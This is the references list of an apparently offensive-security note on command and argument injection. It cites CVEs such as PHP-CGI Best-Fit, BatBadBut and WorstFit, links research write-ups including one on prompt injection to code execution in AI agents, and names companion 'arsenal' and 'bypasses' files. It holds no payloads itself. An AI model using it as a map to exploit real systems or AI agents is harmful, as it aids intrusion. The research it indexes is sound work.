- CVEs — CVE-2024-4577 and CVE-2024-8926 (PHP-CGI Best-Fit), CVE-2024-45720 (svn.exe WorstFit), CVE-2024-24576 / CVE-2024-43402 (Rust BatBadBut), CVE-2024-39930 / CVE-2024-39932 (Gogs), CVE-2024-3400 (PAN-OS), CVE-2025-20281 (Cisco ISE), CVE-2025-3248 (Langflow), CVE-2025-58034 (FortiWeb), CVE-2025-68613 (n8n), CVE-2025-34392 / CVE-2025-13659 (SOAPwn), CVE-2024-0815 (PaddlePaddle), CVE-2025-47901 (Microchip), CVE-2025-44880 (Wavlink adm.cgi) — https://www.cve.org/
- DEVCORE — WorstFit (2025-01-09) — https://devco.re/blog/2025/01/09/worstfit-unveiling-hidden-transformers-in-windows-ansi/
- Flatt Security — BatBadBut (2024-04-09) — https://flatt.tech/research/posts/batbadbut-you-cant-securely-execute-commands-on-windows/
- watchTowr — SOAPwn (2025-12-10) — https://labs.watchtowr.com/soapwn-pwning-net-framework-applications-through-http-client-proxies-and-wsdl/
- Searchlight Cyber — Goja sandbox escape (2026-09-10) — https://www.slcyber.io/blog/beacon-searchlight-researchers-uncover-javascript-sandbox-flaw-enabling-rce-in-zendesk-and-nuclei
- Trail of Bits — Prompt injection to RCE in AI agents (2025-10-22) — https://blog.trailofbits.com/2025/10/22/prompt-injection-to-rce-in-ai-agents/
- vladko312 — Successful Errors (2026-02-22) — https://github.com/vladko312/Research_Successful_Errors
- DEVCORE — CVE-2024-4577 PHP-CGI argument injection — https://devco.re/blog/2024/06/06/security-alert-cve-2024-4577-php-cgi-argument-injection-vulnerability-en/
- Sonar — argument-injection-vectors (exploitable-option catalogue) — https://sonarsource.github.io/argument-injection-vectors/
- HackTricks — Command Injection — https://book.hacktricks.xyz/pentesting-web/command-injection
- Companion files in this folder: [`arsenal.md`](arsenal.md), [`bypasses.md`](bypasses.md)
